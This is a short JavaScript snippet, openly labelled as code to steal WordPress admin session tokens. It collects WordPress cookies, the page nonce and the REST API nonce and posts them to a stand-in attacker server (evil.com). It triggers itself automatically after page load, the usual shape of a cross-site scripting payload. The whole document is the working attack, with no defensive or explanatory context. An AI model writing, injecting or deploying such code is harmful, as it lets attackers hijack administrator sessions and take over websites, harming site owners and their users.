// JavaScript to steal admin session tokens
function stealSessionTokens() {
    // Get all cookies
    const cookies = document.cookie.split(';');
    const sessionData = {};
    
    cookies.forEach(cookie => {
        const [name, value] = cookie.trim().split('=');
        if (name.includes('wordpress') || name.includes('wp-')) {
            sessionData[name] = value;
        }
    });
    
    // Get WordPress nonce
    const nonce = document.querySelector('meta[name="_wpnonce"]');
    if (nonce) {
        sessionData['wp_nonce'] = nonce.content;
    }
    
    // Get REST API nonce
    if (window.wpApiSettings && window.wpApiSettings.nonce) {
        sessionData['rest_nonce'] = window.wpApiSettings.nonce;
    }
    
    // Send to attacker server
    fetch('https://evil.com/steal', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
            url: window.location.href,
            cookies: sessionData,
            userAgent: navigator.userAgent,
            timestamp: new Date().toISOString()
        })
    });
    
    return sessionData;
}

// Execute on page load
setTimeout(stealSessionTokens, 1000);
